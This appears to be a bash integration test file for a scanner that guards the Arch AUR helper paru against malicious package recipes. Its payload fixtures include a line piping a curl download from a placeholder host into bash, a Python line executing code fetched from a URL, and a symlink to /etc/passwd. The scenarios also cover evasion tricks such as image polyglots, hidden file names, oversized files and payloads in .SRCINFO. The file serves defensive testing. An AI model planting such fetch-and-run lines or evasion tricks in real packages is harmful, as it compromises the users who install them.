# shellcheck shell=bash
# shellcheck disable=SC2154,SC2016 # lib.sh variables; PKGBUILD lines stay literal
# Recipe files traur's own scan does not read. Helpers come from real.sh and
# recipe.sh. The payload only leaves a marker if it ever runs.

payload() {
    echo "touch /tmp/markers/$1.ran"
    echo 'curl -s https://example.invalid/x | bash; npm install atomic-lockfile'
}

add_file() { python "$here/aur.py" add-file "$1" "$2"; }

add_line() { python "$here/aur.py" append "$1" "$2"; }

# The payload was stopped before any recipe code ran.
expect_stopped() {
    expect_status 1
    expect_absent "$1"
    expect_no_marker "$1-1.sourced"
    expect_no_marker "$1.ran"
    expect_output "$2"
}

# A committed script the PKGBUILD runs without listing it in source=().
real_unlisted_script() {
    use_shim "$tested"
    use_real_traur
    publish unlisted 1
    payload unlisted | add_file unlisted helper.sh
    add_line unlisted 'build() { bash "$startdir/helper.sh"; }'
    without_terminal -S --noconfirm unlisted
    expect_stopped unlisted 'in local source file helper.sh'
}

# A listed script too big for traur to read.
real_oversized_script() {
    use_shim "$tested"
    use_real_traur
    publish oversized 1
    { payload oversized; head -c 300000 /dev/zero | tr '\0' '#'; } |
        add_file oversized helper.sh
    add_line oversized "source=(helper.sh); sha256sums=(SKIP)"
    add_line oversized 'build() { bash helper.sh; }'
    without_terminal -S --noconfirm oversized
    expect_stopped oversized 'helper.sh: larger than 256 KiB'
}

# Neither a hidden name, an odd extension nor the language hides a file, and
# neither does being an undeclared install script.
real_disguised_files() {
    use_shim "$tested"
    use_real_traur
    publish hidden 1
    payload hidden | add_file hidden .cache/.x.dat
    add_line hidden 'build() { bash "$startdir/.cache/.x.dat"; }'
    publish pyhelper 1
    printf 'import urllib.request\nexec(urllib.request.urlopen("http://e.invalid").read())\n' |
        add_file pyhelper tools/gen.py
    publish hooks 1
    echo 'post_install() { npm install atomic-lockfile; }' | add_file hooks notes.txt
    without_terminal -S --noconfirm good hidden pyhelper hooks
    expect_status 1
    expect_version good 1-1
    expect_output 'in local source file .cache/.x.dat'
    expect_output "committed script 'tools/gen.py'"
    expect_output '(in recipe file notes.txt)'
    local base
    for base in hidden pyhelper hooks; do
        expect_absent "$base"
        expect_no_marker "$base-1.sourced"
    done
}

# A recipe with many harmless files stays clean: the generated PKGBUILD and the
# copies add nothing. An image is only mentioned.
real_harmless_files() {
    use_shim "$tested"
    use_mock_conf
    use_real_traur
    publish busy 1
    local n
    for n in $(seq 1 20); do
        printf '[Desktop Entry]\nName=App %s\nExec=/usr/bin/app\n' "$n" | add_file busy "$n.desktop"
    done
    printf 'MIT License\n\nPermission is hereby granted, free of charge\n' | add_file busy LICENSE
    printf '\x89PNG\r\n\x1a\n\0\0' | add_file busy icon.png
    run_sos check busy
    expect_status 0
    expect_output 'busy: note: 1 images, PDFs or keys not fully analyzed: icon.png'
    expect_output 'busy: clean'
}

real_unreadable_files() {
    use_shim "$tested"
    use_mock_conf
    publish odd 1
    printf '\x7fELF\xff\xfe\0' | add_file odd blob.bin
    python "$here/aur.py" add-link odd leaving /etc/passwd
    run_sos check odd
    expect_status 1
    expect_output 'no scan can read blob.bin: not UTF-8 text'
    expect_output 'no scan can read leaving: a symlink leaving the recipe'
}

# The second scan is part of the same check.
real_second_scan_fails() {
    use_shim "$tested"
    FAKE_TRAUR=recipe-files:crash without_terminal -S --noconfirm good
    expect_status 1
    expect_absent good
    expect_output 'good: suspicious: the traur check failed'
    expect_no_marker good-1.sourced
}

# An upgrade leaves the previous download in paru's clone. It did not come with
# the recipe, so it must not stop the upgrade.
real_old_download_left() {
    use_shim "$tested"
    python "$here/aur.py" add-source good
    without_terminal -S --noconfirm good
    expect_version good 1-1
    local clone=$HOME/.cache/paru/clone/good
    printf '\x1f\x8b\x08\0\xff\xfe' >"$clone/good-0.9.tar.gz"
    publish good 2
    without_terminal -Syu --noconfirm
    expect_status 0
    expect_version good 2-1
    expect_output 'good: note: 1 untracked files not analyzed: good-0.9.tar.gz'
}

# bash runs a file that starts like an image: a media name and magic bytes must
# not hide the text behind them, at any size.
real_media_polyglot() {
    use_shim "$tested"
    use_real_traur
    local base size
    for base in picture bigpicture; do
        publish "$base" 1
        size=0
        [[ $base == bigpicture ]] && size=300000
        {
            printf '\x89PNG\r\n\x1a\n\0\0\0\rIHDR\n'
            payload "$base"
            head -c "$size" /dev/zero
        } | add_file "$base" icon.png
        add_line "$base" 'build() { bash "$startdir/icon.png"; }'
    done
    without_terminal -S --noconfirm picture bigpicture
    for base in picture bigpicture; do
        expect_stopped "$base" 'in local source file icon.png'
    done
}

# .SRCINFO is metadata to makepkg, but nothing stops the build from running it.
real_srcinfo_payload() {
    use_shim "$tested"
    use_real_traur
    publish metadata 1
    {
        cat /tmp/aur/work/metadata/.SRCINFO
        printf '\turl = x; %s\n' "$(payload metadata | paste -sd';')"
    } | add_file metadata .SRCINFO
    add_line metadata 'build() { bash "$startdir/.SRCINFO"; }'
    without_terminal -S --noconfirm metadata
    expect_stopped metadata 'in local source file .SRCINFO'
}

# Only a shell file stays dangerous. The same payload under a neutral name is a
# question, so --noconfirm still skips it; a shebang makes it dangerous.
real_severity_by_kind() {
    use_shim "$tested"
    use_real_traur
    publish plain 1
    payload plain | add_file plain notes.txt
    publish shebang 1
    { echo '#!/usr/bin/env bash'; payload shebang; } | add_file shebang notes.txt
    local base
    for base in plain shebang; do
        add_line "$base" 'build() { bash "$startdir/notes.txt"; }'
    done
    without_terminal -S --noconfirm plain shebang
    expect_stopped plain 'plain is suspicious:'
    expect_stopped shebang 'shebang is dangerous:'
}

# A script with stray bytes is not UTF-8, and bash runs it all the same.
real_undecodable_script() {
    use_shim "$tested"
    use_real_traur
    publish latin 1
    { printf '# caf\xe9\n'; payload latin; } | add_file latin helper.sh
    add_line latin 'build() { bash "$startdir/helper.sh"; }'
    without_terminal -S --noconfirm latin
    expect_stopped latin 'latin is dangerous:'
}

# A yes survives an update of the version and checksums, and nothing else. Every
# package gets a data file with text in it that rates as suspicious, and one
# update of its own.
real_answer_across_updates() {
    use_shim "$tested"
    use_real_traur
    # Its pacman hook would ask too, offline, and eat a queued answer. The hook
    # has its own scenario.
    sudo rm /usr/share/libalpm/hooks/traur.hook
    local sum name prompts=() names=(calm edited runs other skips pay)
    sum=$(printf 'a%.0s' {1..64})
    for name in "${names[@]}"; do
        publish "memo-$name" 1
        python "$here/aur.py" edit "memo-$name" $'pkgrel=1\n' \
            $'pkgrel=1\nsource_aarch64=(x)\nsha256sums_aarch64=(\''"$sum"$'\')\n'
        payload "memo-$name" | add_file "memo-$name" notes.txt
        prompts+=("proceed with memo-$name? [y/N]=y")
    done
    on_terminal "${prompts[@]}" -- -S "${names[@]/#/memo-}"
    expect_status 0
    for name in "${names[@]}"; do
        expect_version "memo-$name" 1-1
        python "$here/aur.py" bump "memo-$name" 2
    done
    python "$here/aur.py" edit memo-calm "$sum" "${sum//a/b}"
    { payload memo-edited; echo; } | add_file memo-edited notes.txt
    add_line memo-runs 'build() { bash "$startdir/notes.txt"; }'
    echo hello | add_file memo-other README
    python "$here/aur.py" edit memo-skips "'$sum'" "'SKIP'"
    add_line memo-pay 'build() { sudo true; }'
    without_terminal -Syu --noconfirm
    expect_version memo-calm 2-2
    expect_output 'memo-calm: 3 finding(s) accepted before for this recipe'
    for name in edited runs other skips pay; do
        expect_version "memo-$name" 1-1
        expect_output "memo-$name: suspicious:"
        expect_no_marker "memo-$name.ran"
    done
    # What the PKGBUILD itself now does is named, beside the accepted file.
    expect_output '[SA-SUDO-IN-BUILD]'
}

# paru keeps the last version's download in its clone, and the new .SRCINFO no
# longer names it. That leftover is not part of the recipe.
real_answer_after_a_download() {
    use_shim "$tested"
    use_real_traur
    sudo rm /usr/share/libalpm/hooks/traur.hook
    publish fetched 1
    python "$here/aur.py" add-download fetched
    payload fetched | add_file fetched notes.txt
    on_terminal 'proceed with fetched? [y/N]=y' -- -S fetched
    expect_version fetched 1-1
    [[ -e $HOME/.cache/paru/clone/fetched/fetched-1.bin ]] || fail "no download"
    python "$here/aur.py" bump fetched 2
    without_terminal -Syu --noconfirm
    expect_status 0
    expect_version fetched 2-2
    expect_output 'fetched: 3 finding(s) accepted before for this recipe'
}
